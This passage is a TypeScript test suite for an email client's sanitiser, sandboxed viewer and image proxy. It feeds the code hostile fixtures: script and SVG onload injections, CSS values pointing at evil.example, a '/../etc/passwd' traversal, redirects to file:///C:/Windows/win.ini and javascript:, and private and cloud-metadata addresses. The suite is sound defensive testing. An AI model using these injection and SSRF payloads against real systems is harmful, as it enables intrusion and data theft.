    deepEqual(seen.attributes.filter((a) => a.value.includes('203.0.113.7')).map((a) => `${a.tag}.${a.name}`), ['a.href'], 'namely in its href');
    deepEqual(proxy.remote, mode === 'allowed' ? [`${probe}/background.png`] : [], 'and allowing pictures loads the background, nothing else');
    for (const text of ['Your access to online banking will be suspended', 'Dear customer', 'Open the secure form', 'Hansabank AG']) includes(seen.text, text, 'the text stays readable');
    excludes(seen.text, /pwned|script-ran|fetch\(/, 'no script source shows up as text');
  }
});

test('a newsletter keeps its layout, loses its pixels, and loads pictures only when allowed', () => {
  const base = 'https://cdn.northwind-outdoors.example';
  const blocked = clean(newsletterHtml(base));
  assertInert(blocked.html, blocked.css, 'newsletter, pictures blocked');
  deepEqual([blocked.remoteImages, blocked.trackersBlocked], [3, 2], 'three pictures, two pixels');
  deepEqual(blocked.removed, { scripts: 0, forms: 0, embeds: 0, styles: 0 }, 'nothing active in it');
  equal((blocked.html.match(/class="mf-blocked"/g) ?? []).length, 3, 'three placeholders');
  excludes(blocked.html, /open\.gif|pixel\.png|<img/, 'no pixel and no picture element');
  equal(blocked.css, '.btn { background: #0f5c4d; color: #ffffff }', 'its style sheet is kept');
  deepEqual(
    blocked.links.map((l) => [l.text, l.url, l.mismatch]),
    [
      ['See the collection', 'https://shop.northwind-outdoors.example/autumn?utm_source=newsletter&utm_medium=email&mc_eid=8f3a91c2', false],
      ['Unsubscribe', 'https://news.northwind-outdoors.example/unsubscribe?u=8f3a91c2', false],
    ],
    'both links are listed as they are (tracking parameters are removed when a link is opened)',
  );
  const proxy = proxied();
  const allowed = sanitizeHtml(newsletterHtml(base), proxy.options);
  assertInert(allowed.html, allowed.css, 'newsletter, pictures allowed');
  deepEqual(proxy.remote, [`${base}/hero-autumn.jpg`, `${base}/pack-fjell38.jpg`, `${base}/merino-crew.jpg`], 'exactly the three pictures are loaded');
  deepEqual([allowed.remoteImages, allowed.trackersBlocked], [3, 2], 'the pixels stay blocked');
  equal((allowed.html.match(/<img /g) ?? []).length, 3, 'three picture elements');
  excludes(allowed.html, 'northwind-outdoors.example/hero', 'none of them points at the web');
  includes(allowed.html, '<table role="presentation" width="600" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:12px;overflow:hidden">', 'the layout is untouched');
});

/* ====================================================================== */
group('Sandbox: documents and their policy');
/* ====================================================================== */

const THEME: ViewTheme = { dark: false, bg: '#ffffff', text: '#111111', muted: '#666666', accent: '#0b6bcb', border: '#dddddd' };
const HTML_BYTES = Buffer.from('<html><script>alert(1)</script></html>');
const SVG_BYTES = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>');

function sampleView(viewer: Viewer, remote: string[] = []): string {
  return viewer.create({
    body: '<p>Body text</p>',
    css: 'p{color:red}',
    theme: THEME,
    plain: false,
    darkReader: false,
    textSize: 14,
    inline: [
      { mimeType: 'image/png', content: PNG },
      { mimeType: 'image/png', content: HTML_BYTES },
      { mimeType: 'image/svg+xml', content: SVG_BYTES },
      { mimeType: 'text/html', content: PNG },
    ],
    attachments: new Map([
      [0, { mimeType: 'image/png', content: PNG, filename: 'a.png' }],
      [1, { mimeType: 'text/plain', content: Buffer.from('plain <b>text</b> & more') }],
      [2, { mimeType: 'text/html', content: Buffer.from('<script>alert(1)</script><h1>Attached page</h1>') }],
      [3, { mimeType: 'application/json', content: Buffer.from('{"a":"</div></body><script>alert(1)</script>"}') }],
      [4, { mimeType: 'application/zip', content: Buffer.from('PK\u0003\u0004') }],
      [5, { mimeType: 'image/svg+xml', content: SVG_BYTES }],
      [6, { mimeType: 'message/rfc822', content: Buffer.from('Subject: inner\r\n\r\n<script>alert(1)</script>') }],
      [7, { mimeType: 'image/png', content: HTML_BYTES }],
    ]),
    remote,
  });
}

function directives(csp: string): Map<string, string[]> {
  const out = new Map<string, string[]>();
  for (const part of csp.split(';')) {
    const [name, ...values] = part.trim().split(/\s+/);
    if (name) out.set(name, values);
  }
  return out;
}

async function get(viewer: Viewer, url: string, method = 'GET'): Promise<{ status: number; type: string; headers: Headers; bytes: Buffer; text: string }> {
  const response = await viewer.handle({ url, method });
  const bytes = Buffer.from(await response.arrayBuffer());
  return { status: response.status, type: response.headers.get('content-type') ?? '', headers: response.headers, bytes, text: bytes.toString('utf8') };
}

test('the policy of the sandbox allows inline styles and its own pictures – nothing else', () => {
  const policy = directives(VIEW_CSP);
  for (const name of ['default-src', 'script-src', 'connect-src', 'object-src', 'frame-src', 'media-src', 'font-src', 'form-action', 'base-uri']) deepEqual(policy.get(name), ["'none'"], `${name} is 'none'`);
  deepEqual(policy.get('img-src'), [`${VIEW_SCHEME}:`, 'data:'], 'pictures come from the sandbox itself or are embedded');
  deepEqual(policy.get('style-src'), ["'unsafe-inline'"], 'styles are inline only');
  deepEqual(policy.get('sandbox'), [], 'the sandbox directive grants nothing: no scripts, no forms, no pop-ups, no navigation, no own origin');
  deepEqual([...policy.keys()].sort(), ['base-uri', 'connect-src', 'default-src', 'font-src', 'form-action', 'frame-src', 'img-src', 'media-src', 'object-src', 'sandbox', 'script-src', 'style-src'], 'and these are all directives');
  excludes(VIEW_CSP, /\*|https?:|unsafe-eval|unsafe-hashes|blob:|filesystem:|allow-|'self'|wasm/, 'no wildcard, no web address, no eval, no relaxation');
  equal(VIEW_SCHEME, 'mailfish-view', 'the scheme of the sandbox');
});

test('every route answers with the right thing, and every answer carries the policy', async () => {
  const viewer = new Viewer({ allowPrivate: true });
  const token = sampleView(viewer);
  const at = (route: string): string => `${VIEW_SCHEME}://${token}${route}`;
  equal(viewer.urlOf(token), at('/'), 'the address of the document');
  equal(Viewer.pathFor('cid', token, 3), at('/cid/3'), 'the address of an inline picture');
  equal(viewer.has(token), true, 'the view is registered');

  const expectations: [string, number, string][] = [
    ['/', 200, 'text/html; charset=utf-8'],
    ['/cid/0', 200, 'image/png'],
    ['/cid/1', 415, ''], // declared a picture, but the bytes are HTML
    ['/cid/2', 415, ''], // SVG can carry scripts and is never served
    ['/cid/3', 415, ''], // a picture declared as HTML
    ['/cid/4', 404, ''],
    ['/cid/-1', 404, ''],
    ['/cid/1.5', 404, ''],
    ['/cid/abc', 404, ''],
    ['/cid/', 404, ''],
    ['/cid', 404, ''],
    ['/cid/0/extra', 404, ''],
    ['/att/0', 200, 'image/png'],
    ['/att/1', 415, ''], // attachments are only ever served as pictures …
    ['/att/2', 415, ''], // … so an HTML attachment can never become a page of the sandbox
    ['/att/3', 415, ''],
    ['/att/4', 415, ''],
    ['/att/5', 415, ''],
    ['/att/6', 415, ''],
    ['/att/7', 415, ''],
    ['/att/99', 404, ''],
    ['/preview/0', 200, 'text/html; charset=utf-8'],
    ['/preview/1', 200, 'text/html; charset=utf-8'],
    ['/preview/2', 200, 'text/html; charset=utf-8'],
    ['/preview/3', 200, 'text/html; charset=utf-8'],
    ['/preview/4', 415, ''],
    ['/preview/5', 415, ''],
    ['/preview/6', 200, 'text/html; charset=utf-8'],
    ['/preview/7', 200, 'text/html; charset=utf-8'],
    ['/preview/99', 404, ''],
    ['/img/0', 404, ''], // no remote picture was allowed
    ['/source/0', 404, ''],
    ['/../etc/passwd', 404, ''],
    ['/att/0?download=1', 200, 'image/png'],
  ];
  for (const [route, status, type] of expectations) {
    const answer = await get(viewer, at(route));
    equal(answer.status, status, `${route}: status`);
    equal(answer.type, type, `${route}: type`);
    equal(answer.headers.get('content-security-policy'), VIEW_CSP, `${route}: the policy`);
    equal(answer.headers.get('x-content-type-options'), 'nosniff', `${route}: the type is not to be guessed`);
    equal(answer.headers.get('referrer-policy'), 'no-referrer', `${route}: no referrer`);
    equal(answer.headers.get('cache-control'), 'no-store', `${route}: nothing is kept`);
    if (status !== 200) equal(answer.bytes.length, 0, `${route}: a refusal has no body`);
    if (type === 'image/png') assert(answer.bytes.equals(PNG), `${route}: the bytes of the picture`);
  }

  const page = await get(viewer, at('/'));
  const seen = assertInert(page.text, '', 'the document', { document: true });
  equal(seen.text, 'Body text', 'the document shows the body');
  includes(page.text, '<meta name="referrer" content="no-referrer">', 'and forbids referrers once more');
  equal(seen.styles.length, 2, 'it has the style sheet of the sandbox and the one of the message');
  equal(seen.styles[1], 'p{color:red}', 'the style sheet of the message comes last');

  const picture = await get(viewer, at('/preview/0'));
  const pictureSeen = assertInert(picture.text, '', 'the preview of a picture', { document: true });
  deepEqual(pictureSeen.attributes.filter((a) => a.name === 'src').map((a) => a.value), [at('/att/0')], 'it shows the attachment from the sandbox');
  for (const [route, text] of [
    ['/preview/1', 'plain <b>text</b> & more'],
    ['/preview/2', '<script>alert(1)</script><h1>Attached page</h1>'],
    ['/preview/3', '{"a":"</div></body><script>alert(1)</script>"}'],
    ['/preview/6', 'Subject: inner\r\n\r\n<script>alert(1)</script>'],
  ] as const) {
    const preview = await get(viewer, at(route));
    const previewSeen = assertInert(preview.text, '', `${route}`, { document: true });
    deepEqual(previewSeen.tags.filter((tag) => !['html', 'head', 'meta', 'style', 'body'].includes(tag)), ['div'], `${route}: one block of text, no element from the attachment`);
    equal(previewSeen.text.replace(/\r/g, ''), text.replace(/\r/g, ''), `${route}: the attachment is shown as text, character for character`);
    assertRaw(preview.text.replace(/<style>[\s\S]*?<\/style>/g, '').replace(/<meta charset="utf-8">/, ''), `${route}`);
  }

  for (const method of ['POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS', 'get', '']) {
    const answer = await get(viewer, at('/'), method);
    equal(answer.status, 405, `${method || 'no method'} is refused`);
    equal(answer.headers.get('content-security-policy'), VIEW_CSP, 'with the policy');
  }
  equal((await get(viewer, 'not a url')).status, 400, 'an address that is none');
  equal((await get(viewer, `${VIEW_SCHEME}://${Viewer.newToken()}/`)).status, 404, 'an unknown token');
  equal((await get(viewer, `${VIEW_SCHEME}://${token.slice(0, 31)}/`)).status, 404, 'a shortened token');
  equal((await get(viewer, `${VIEW_SCHEME}://${token}0/`)).status, 404, 'a lengthened token');
  equal((await get(viewer, `${VIEW_SCHEME}:///`)).status, 404, 'no token at all');
  equal((await get(viewer, `${VIEW_SCHEME}://contact/someone`)).status, 404, 'a contact photo nobody provides');
  equal((await get(viewer, `${VIEW_SCHEME}://draft/d1/a1`)).status, 404, 'a draft picture nobody provides');

  viewer.close(token);
  equal(viewer.has(token), false, 'a closed view is forgotten');
  for (const route of ['/', '/cid/0', '/att/0', '/preview/1']) equal((await get(viewer, at(route))).status, 404, `${route} of a closed view`);
  const again = sampleView(viewer);
  const other = sampleView(viewer);
  viewer.clear();
  equal(viewer.has(again) || viewer.has(other), false, 'clearing forgets every view');
});

test('pictures of contacts and drafts are served as pictures only', async () => {
  const viewer = new Viewer();
  viewer.setContactPhotos(async (id) => (id === 'c 1' ? { mimeType: 'image/png', content: PNG } : id === 'html' ? { mimeType: 'image/png', content: HTML_BYTES } : id === 'svg' ? { mimeType: 'image/svg+xml', content: SVG_BYTES } : null));
  viewer.setDraftResources((draftId, attachmentId) => (draftId !== 'd1' ? null : attachmentId === 'own' ? { mimeType: 'image/png', content: PNG, foreign: false } : attachmentId === 'foreign' ? { mimeType: 'image/png', content: PNG, foreign: true } : attachmentId === 'doc' ? { mimeType: 'application/pdf', content: Buffer.from('%PDF-1.4'), foreign: false } : null));
  const cases: [string, number][] = [
    ['contact/c%201', 200],
    ['contact/html', 415],
    ['contact/svg', 415],
    ['contact/unknown', 404],
    ['contact/c%201/extra', 404],
    ['contact/', 404],
    ['draft/d1/own', 200],
    ['draft/d1/foreign', 404], // pictures taken over from a received message are not shown inside the editor
    ['draft/d1/doc', 415],
    ['draft/d1/missing', 404],
    ['draft/d2/own', 404],
    ['draft/d1', 404],
  ];
  for (const [route, status] of cases) {
    const answer = await get(viewer, `${VIEW_SCHEME}://${route}`);
    equal(answer.status, status, route);
    equal(answer.headers.get('content-security-policy'), VIEW_CSP, `${route}: the policy`);
    if (status === 200) assert(answer.type === 'image/png' && answer.bytes.equals(PNG), `${route}: the picture`);
  }
});

test('a picture is served by what its bytes are, not by what it is called', async () => {
  const viewer = new Viewer();
  const html = Buffer.from('<html><body><script>alert(1)</script></body></html>');
  const resources: [string, Buffer, number, string][] = [
    ['image/png', PNG, 200, 'image/png'],
    ['image/jpeg', JPEG, 200, 'image/jpeg'],
    ['image/gif', GIF, 200, 'image/gif'],
    ['image/webp', WEBP, 200, 'image/webp'],
    ['image/bmp', BMP, 200, 'image/bmp'],
    // Names some programs use instead of the registered ones.
    ['image/jpg', JPEG, 200, 'image/jpeg'],
    ['image/pjpeg', JPEG, 200, 'image/jpeg'],
    ['image/x-png', PNG, 200, 'image/png'],
    // The declared type is wrong: the bytes decide what is sent.
    ['image/gif', PNG, 200, 'image/png'],
    ['image/png', JPEG, 200, 'image/jpeg'],
    // No picture at all, whatever it claims.
    ['image/png', html, 415, ''],
    ['image/jpg', html, 415, ''],
    ['image/jpeg', SVG_BYTES, 415, ''],
    ['image/png', Buffer.alloc(0), 415, ''],
    ['image/png', Buffer.from('GIF'), 415, ''],
    // Pictures the sandbox does not show, and things that are no pictures.
    ['image/svg+xml', SVG_BYTES, 415, ''],
    ['image/svg+xml', PNG, 415, ''],
    ['image/tiff', PNG, 415, ''],
    ['text/html', PNG, 415, ''],
    ['text/html', html, 415, ''],
    ['application/octet-stream', PNG, 415, ''],
    ['', PNG, 415, ''],
  ];
  const token = viewer.create({ body: '', css: '', theme: THEME, plain: false, darkReader: false, textSize: 14, inline: resources.map(([mimeType, content]) => ({ mimeType, content })), attachments: new Map(resources.map(([mimeType, content], index) => [index, { mimeType, content }])), remote: [] });
  for (const [index, [declared, content, status, type]] of resources.entries()) {
    for (const kind of ['cid', 'att']) {
      const answer = await get(viewer, `${VIEW_SCHEME}://${token}/${kind}/${index}`);
      deepEqual([answer.status, answer.type], [status, type], `${kind}: "${declared}" with ${content.length} bytes`);
      if (status === 200) assert(answer.bytes.equals(content), 'the bytes are passed on unchanged');
      else equal(answer.bytes.length, 0, 'nothing is passed on');
      equal(answer.headers.get('x-content-type-options'), 'nosniff', 'and the browser is told not to guess');
    }
  }
});

test('addresses of the sandbox cannot be guessed, and forgotten views do not pile up', () => {
  const tokens = new Set<string>();
  for (let i = 0; i < 2000; i++) {
    const token = Viewer.newToken();
    assert(/^[0-9a-f]{32}$/.test(token), 'a token has 128 random bits, written as 32 hex digits');
    tokens.add(token);
  }
  equal(tokens.size, 2000, 'no token comes twice');
  const viewer = new Viewer();
  const created: string[] = [];
  for (let i = 0; i < 70; i++) created.push(sampleView(viewer));
  equal(new Set(created).size, 70, 'every view gets its own token');
  assert(created.every((token) => /^[0-9a-f]{32}$/.test(token)), 'of the same kind');
  deepEqual(created.map((token) => viewer.has(token)), [...Array<boolean>(10).fill(false), ...Array<boolean>(60).fill(true)], 'only the 60 newest views are kept');
  const fixed = viewer.create({ body: '', css: '', theme: THEME, plain: true, darkReader: false, textSize: 14, inline: [], attachments: new Map(), remote: [], token: 'a'.repeat(32) });
  equal(fixed, 'a'.repeat(32), 'a token prepared in advance is used');
});

test('the style sheet of the sandbox takes only colours and sizes from outside', () => {
  const css = documentCss(THEME, { plain: true, darkReader: false, textSize: 15 });
  includes(css, 'html{background:#ffffff;color:#111111;color-scheme:light;}', 'plain text uses the colours of the application');
  includes(css, 'font:15px/1.55', 'and the chosen size');
  includes(css, 'a{color:#0b6bcb;}', 'links use the accent colour');
  const html = documentCss({ ...THEME, dark: true, bg: '#101010', text: '#eeeeee' }, { plain: false, darkReader: false, textSize: 14 });
  includes(html, 'html{background:#ffffff;color:#1b1f27;color-scheme:light;}', 'an HTML message is shown on paper white, whatever the theme');
  excludes(html, 'invert', 'unless the dark reader is on');
  const dark = documentCss({ ...THEME, dark: true }, { plain: false, darkReader: true, textSize: 14 });
  includes(dark, 'html{background:#ffffff;color:#1b1f27;color-scheme:light;filter:invert(1) hue-rotate(180deg);}', 'the dark reader inverts the page');
  includes(dark, 'img,.mf-blocked{filter:invert(1) hue-rotate(180deg);}', 'and turns pictures back');
  excludes(documentCss({ ...THEME, dark: false }, { plain: false, darkReader: true, textSize: 14 }), 'invert', 'a light theme needs no dark reader');
  excludes(documentCss({ ...THEME, dark: true }, { plain: true, darkReader: true, textSize: 14 }), 'invert', 'plain text is dark by itself');
  includes(documentCss({ ...THEME, dark: true }, { plain: true, darkReader: false, textSize: 14 }), 'color-scheme:dark', 'with dark scroll bars');
  includes(documentCss(THEME, { plain: true, darkReader: false, textSize: 14, monospace: true }), '.mf-plain{white-space:pre-wrap;font-family:"Cascadia Mono"', 'a fixed-width font on request');
  for (const [size, expected] of [[1000, 28], [-5, 9], [0, 14], [Number.NaN, 14], [13.6, 14], [Number.POSITIVE_INFINITY, 28], [Number.NEGATIVE_INFINITY, 9]] as const) includes(documentCss(THEME, { plain: true, darkReader: false, textSize: size }), `font:${expected}px/1.55`, `a text size of ${size} becomes ${expected}`);
  // Colours are the only text that comes from the window; anything that is not a colour is replaced.
  const hostile = { dark: false, bg: 'red;}</style><script>alert(1)</script>', text: 'url(https://evil.example/x.png)', muted: '#fff;background:url(https://evil.example/y)', accent: 'expression(alert(1))', border: '#12345' };
  const safe = documentCss(hostile as ViewTheme, { plain: true, darkReader: false, textSize: 14 });
  excludes(safe, /evil\.example|<|script|expression|url\(/, 'a colour that is none cannot inject anything');
  includes(safe, 'html{background:#ffffff;color:#1b1f27;', 'the defaults are used instead');
  for (const options of [{ plain: true, darkReader: false, textSize: 14 }, { plain: false, darkReader: true, textSize: 14 }]) excludes(documentCss(THEME, options), /url\(|@import|https?:/, 'the style sheet itself loads nothing');
});

test('what can be previewed inside the sandbox', () => {
  for (const type of ['image/png', 'image/jpeg', 'image/gif', 'image/webp', 'image/bmp', 'image/avif', 'image/x-icon', 'image/jpg', 'image/pjpeg', 'image/x-png', 'text/plain', 'text/html', 'text/csv', 'text/calendar', 'application/json', 'message/rfc822']) equal(canPreview(type), true, type);
  for (const type of ['image/svg+xml', 'application/pdf', 'application/zip', 'application/octet-stream', 'application/javascript', 'application/xhtml+xml', 'application/xml', 'video/mp4', 'audio/mpeg', 'image/tiff', '']) equal(canPreview(type), false, type || 'no type');
});

/* ====================================================================== */
group('Picture proxy');
/* ====================================================================== */

test('addresses inside the local network are recognised', () => {
  const inside = [
    '0.0.0.0', '0.1.2.3', '10.0.0.1', '10.255.255.255', '127.0.0.1', '127.255.255.254', '100.64.0.1', '100.127.255.255', '169.254.0.1', '169.254.169.254', '172.16.0.1', '172.31.255.255', '192.168.0.1', '192.168.255.255',
    '192.0.0.1', '192.0.2.1', '198.18.0.1', '198.19.255.255', '224.0.0.1', '239.255.255.250', '240.0.0.1', '255.255.255.255',
    '::', '::1', '::ffff:127.0.0.1', '::ffff:10.0.0.1', '::ffff:192.168.1.1', '::ffff:169.254.169.254', '::ffff:7f00:1', '::ffff:a00:1', '::FFFF:127.0.0.1',
    'fc00::1', 'fd12:3456:789a::1', 'fdff:ffff:ffff:ffff:ffff:ffff:ffff:ffff', 'fe80::1', 'febf::1', 'FE80::1', 'ff02::1', 'ff0e::1', '64:ff9b::7f00:1',
    // The same addresses in other spellings, and IPv4 addresses carried inside IPv6 ones.
    '0:0:0:0:0:0:0:1', '0000:0000:0000:0000:0000:0000:0000:0001', '::0001', '0::1', '0:0:0:0:0:0:0:0', '::127.0.0.1', '::7f00:1', '::10.0.0.1', '0:0:0:0:0:ffff:7f00:1', '0:0:0:0:0:ffff:127.0.0.1',
    // Everything outside 2000::/3 is not handed out to anybody.
    '100::1', '1::1', '4000::1', '8000::1', 'e000::1', 'fec0::1',
    // A private IPv4 address behind the translation prefix of IPv6-only networks, inside 6to4, a tunnel, a zone.
    '64:ff9b::a00:1', '64:ff9b::192.168.1.1', '64:ff9b:1::808:808', '2002:c0a8:101::1', '2002:7f00:1::', '2002::1', '2001:0:4136:e378:8000:63bf:3fff:fdd2', '2001:db8::1', 'fe80::1%eth0',
  ];
  for (const address of inside) equal(isPrivateAddress(address), true, `${address} is not on the internet`);
  const outside = [
    '1.1.1.1', '8.8.8.8', '9.255.255.255', '11.0.0.1', '93.184.216.34', '100.63.255.255', '100.128.0.1', '126.255.255.255', '128.0.0.1', '169.253.255.255', '169.255.0.1', '172.15.255.255', '172.32.0.1',
    '192.0.1.1', '192.0.3.1', '192.0.66.2', '192.0.73.2', '192.167.255.255', '192.169.0.1', '198.17.255.255', '198.20.0.1', '223.255.255.255',
    '2606:4700:4700::1111', '2a00:1450:4001:81b::200e', '2001:4860:4860::8888', '::ffff:8.8.8.8', '::ffff:93.184.216.34',
    // A public IPv4 address stays public in every wrapping: mapped in hex, translated (NAT64), 6to4.
    '::ffff:808:808', '0:0:0:0:0:ffff:808:808', '64:ff9b::808:808', '64:ff9b::8.8.8.8', '2002:808:808::1',
  ];
  for (const address of outside) equal(isPrivateAddress(address), false, `${address} is on the internet`);
  // What is not an address at all is never treated as a public one.
  for (const nonsense of ['', 'localhost', 'example.org', '127.0.0.1:80', '1.2.3', '256.1.1.1', '[::1]', '0x7f.0.0.1', '2130706433', ' 8.8.8.8']) equal(isPrivateAddress(nonsense), true, `"${nonsense}" is not a public address`);
});

const JPEG = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]), Buffer.from('JFIF\u0000', 'latin1'), Buffer.alloc(16)]);
const GIF = Buffer.from('GIF89a\u0001\u0000\u0001\u0000\u0000\u0000\u0000;', 'latin1');
const WEBP = Buffer.concat([Buffer.from('RIFF', 'latin1'), Buffer.from([0x1a, 0, 0, 0]), Buffer.from('WEBPVP8 ', 'latin1'), Buffer.alloc(18)]);
const BMP = Buffer.concat([Buffer.from('BM', 'latin1'), Buffer.alloc(52)]);

/** A web server for pictures – and for everything a hostile one might answer instead. */
const pictures = lazy(() =>
  httpMock((request, response) => {
    response.on('error', () => undefined);
    const route = request.url.split('?')[0];
    const send = (status: number, headers: http.OutgoingHttpHeaders, body: Buffer | string = ''): void => {
      response.writeHead(status, headers);
      response.end(body);
    };
    const hop = /^\/hop\/(\d+)$/.exec(route);
    if (hop) return Number(hop[1]) === 0 ? send(200, { 'Content-Type': 'image/png' }, PNG) : send(302, { Location: `/hop/${Number(hop[1]) - 1}` });
    switch (route) {
      case '/ok.png':
        return send(200, { 'Content-Type': 'image/png', 'Set-Cookie': 'tracking=abc123; Path=/; Max-Age=31536000' }, PNG);
      case '/photo.jpg':
        return send(200, { 'Content-Type': 'image/jpeg; charset=binary' }, JPEG);
      case '/anim.gif':
        return send(200, { 'Content-Type': 'IMAGE/GIF' }, GIF);
      case '/modern.webp':
        return send(200, { 'Content-Type': 'image/webp' }, WEBP);
      case '/old.bmp':
        return send(200, { 'Content-Type': 'image/bmp' }, BMP);
      case '/mislabelled':
        return send(200, { 'Content-Type': 'image/gif' }, PNG); // the bytes decide: this is a PNG
      case '/octet':
        return send(200, { 'Content-Type': 'application/octet-stream' }, PNG);
      case '/untyped':
        return send(200, {}, PNG);
      case '/lying.png':
        return send(200, { 'Content-Type': 'image/png' }, '<html><script>alert(1)</script></html>');
      case '/page.html':
        return send(200, { 'Content-Type': 'text/html' }, PNG);
      case '/script.js':
        return send(200, { 'Content-Type': 'application/javascript' }, PNG);
      case '/vector.svg':
        return send(200, { 'Content-Type': 'image/svg+xml' }, '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>');
      case '/empty.png':
        return send(200, { 'Content-Type': 'image/png' }, '');
      case '/huge.png':
        return send(200, { 'Content-Type': 'image/png' }, Buffer.concat([PNG, Buffer.alloc(12 * 1024 * 1024)]));
      case '/just-fits.png':
        return send(200, { 'Content-Type': 'image/png' }, Buffer.concat([PNG, Buffer.alloc(12 * 1024 * 1024 - PNG.length)]));
      case '/missing.png':
        return send(404, { 'Content-Type': 'image/png' }, PNG);
      case '/error.png':
        return send(500, { 'Content-Type': 'image/png' }, PNG);
      case '/partial.png':
        return send(206, { 'Content-Type': 'image/png' }, PNG);
      case '/no-content':
        return send(204, {});
      case '/login-wall':
        return send(401, { 'WWW-Authenticate': 'Basic realm="tracking"' }, PNG);
      case '/loop':
        return send(302, { Location: '/loop' });
      case '/relative':
        return send(301, { Location: 'ok.png' });
      case '/permanent':
        return send(308, { Location: `http://127.0.0.1:${request.headers.host?.split(':')[1]}/ok.png` });
      case '/to-file':
        return send(302, { Location: 'file:///C:/Windows/win.ini' });
      case '/to-script':
        return send(302, { Location: 'javascript:alert(1)' });
      case '/to-data':
        return send(302, { Location: `data:image/png;base64,${PNG.toString('base64')}` });
      case '/to-ftp':
        return send(302, { Location: 'ftp://127.0.0.1/ok.png' });
      case '/to-nowhere':
        return send(302, {});
      case '/silent':
        return; // never answers
      default:
        return send(404, {});
    }
  }),
);

test('the proxy fetches pictures – and only pictures', async () => {
  const mock = await pictures();
  const fetchOne = (route: string): Promise<{ mimeType: string; content: Buffer } | null> => fetchRemoteImage(`${mock.origin}${route}`, { allowPrivate: true });
  const good: [string, string, Buffer][] = [
    ['/ok.png', 'image/png', PNG],
    ['/photo.jpg', 'image/jpeg', JPEG],
    ['/anim.gif', 'image/gif', GIF],
    ['/modern.webp', 'image/webp', WEBP],
    ['/old.bmp', 'image/bmp', BMP],
    ['/mislabelled', 'image/png', PNG],
    ['/octet', 'image/png', PNG],
    ['/untyped', 'image/png', PNG],
    ['/ok.png?size=large&v=2', 'image/png', PNG],
  ];
  for (const [route, type, bytes] of good) {
    const picture = await fetchOne(route);
    assert(picture !== null, `${route} is fetched`);
    equal(picture.mimeType, type, `${route}: the type follows from the bytes`);
    assert(picture.content.equals(bytes), `${route}: the bytes arrive unchanged`);
  }
  for (const [route, why] of [
    ['/lying.png', 'HTML that calls itself a picture'],
    ['/page.html', 'a picture that calls itself a page'],
    ['/script.js', 'a picture that calls itself a script'],
    ['/vector.svg', 'SVG, which can carry scripts'],
    ['/empty.png', 'an empty answer'],
    ['/missing.png', 'a 404, even with a picture in it'],
    ['/error.png', 'a 500'],
    ['/partial.png', 'a 206'],
    ['/no-content', 'a 204'],
    ['/login-wall', 'a request for a password'],
    ['/nothing-here', 'an unknown address'],
  ] as const) {
    equal(await fetchOne(route), null, why);
  }
});

test('the proxy tells the server nothing about the reader', async () => {
  const mock = await pictures();
  const before = mock.requests.length;
  await fetchRemoteImage(`${mock.origin}/ok.png?first`, { allowPrivate: true });
  await fetchRemoteImage(`${mock.origin}/ok.png?second`, { allowPrivate: true });
  await fetchRemoteImage(`${mock.origin}/hop/2`, { allowPrivate: true });
  const seen = mock.requests.slice(before);
  equal(seen.length, 5, 'five requests reached the server');
  for (const request of seen) {
    equal(request.method, 'GET', 'a plain GET');
    equal(request.body, '', 'without a body');
    deepEqual(Object.keys(request.headers).sort(), ['accept', 'accept-encoding', 'connection', 'host', 'user-agent'], `${request.url}: these headers and no others`);
    equal(request.headers['user-agent'], 'Mozilla/5.0', 'a user agent that says nothing');
    equal(request.headers.accept, 'image/avif,image/webp,image/png,image/jpeg,image/gif,image/*;q=0.8', 'pictures are asked for');
    equal(request.headers['accept-encoding'], 'identity', 'uncompressed');
    equal(request.headers.connection, 'close', 'and every picture gets its own connection');
    for (const header of ['cookie', 'referer', 'origin', 'authorization', 'accept-language', 'dnt', 'sec-fetch-site', 'if-none-match', 'if-modified-since', 'x-requested-with']) assert(!(header in request.headers), `no ${header} header`);
    excludes(JSON.stringify(request.headers).toLowerCase(), /mailfish|electron|tracking=abc123/, 'neither the program nor an earlier cookie is mentioned');
  }
  equal(seen[1].url, '/ok.png?second', 'the cookie the first answer tried to set did not come back with the second request');
});

test('answers that are too large or never come are given up', async () => {
  const mock = await pictures();
  const fits = await fetchRemoteImage(`${mock.origin}/just-fits.png`, { allowPrivate: true });
  equal(fits?.content.length, 12 * 1024 * 1024, 'twelve megabytes are the limit');
  equal(await fetchRemoteImage(`${mock.origin}/huge.png`, { allowPrivate: true }), null, 'one byte more is refused');
  const started = Date.now();
  equal(await fetchRemoteImage(`${mock.origin}/silent`, { allowPrivate: true, timeoutMs: 300 }), null, 'a server that never answers is given up');
  assert(Date.now() - started < 5000, 'after the time that was set, not the default one');
  equal(await fetchRemoteImage(`http://127.0.0.1:${await closedPort()}/x.png`, { allowPrivate: true, timeoutMs: 2000 }), null, 'a server that is not there');
});

test('redirects are followed four times, and only to web addresses', async () => {
  const mock = await pictures();
  const requestsFor = async (route: string): Promise<{ result: unknown; urls: string[] }> => {
    const before = mock.requests.length;
    const result = await fetchRemoteImage(`${mock.origin}${route}`, { allowPrivate: true });
    return { result, urls: mock.requests.slice(before).map((r) => r.url) };
  };
  const four = await requestsFor('/hop/4');
  assert(four.result !== null, 'four redirects lead to the picture');
  deepEqual(four.urls, ['/hop/4', '/hop/3', '/hop/2', '/hop/1', '/hop/0'], 'one request per step');
  const five = await requestsFor('/hop/5');
  equal(five.result, null, 'the fifth redirect is not followed');
  deepEqual(five.urls, ['/hop/5', '/hop/4', '/hop/3', '/hop/2', '/hop/1'], 'and the address behind it is never asked');
  const loop = await requestsFor('/loop');
  equal(loop.result, null, 'a loop ends');
  equal(loop.urls.length, 5, 'after five requests');
  assert((await requestsFor('/relative')).result !== null, 'a relative redirect is resolved against the address it came from');
  assert((await requestsFor('/permanent')).result !== null, 'a permanent redirect is followed as well');
  for (const route of ['/to-file', '/to-script', '/to-data', '/to-ftp', '/to-nowhere']) {
    const answer = await requestsFor(route);
    equal(answer.result, null, `${route} leads nowhere`);
    deepEqual(answer.urls, [route], `${route}: nothing else was asked`);
  }
});

/** Runs `run` and reports every attempt to open an HTTP(S) connection during it. */
async function watchingRequests<T>(run: () => Promise<T>): Promise<{ value: T; attempts: number }> {
  let attempts = 0;
  const modules = [http, https] as unknown as { request: (...args: unknown[]) => unknown }[];
  const originals = modules.map((m) => m.request);
  modules.forEach((m, index) => {
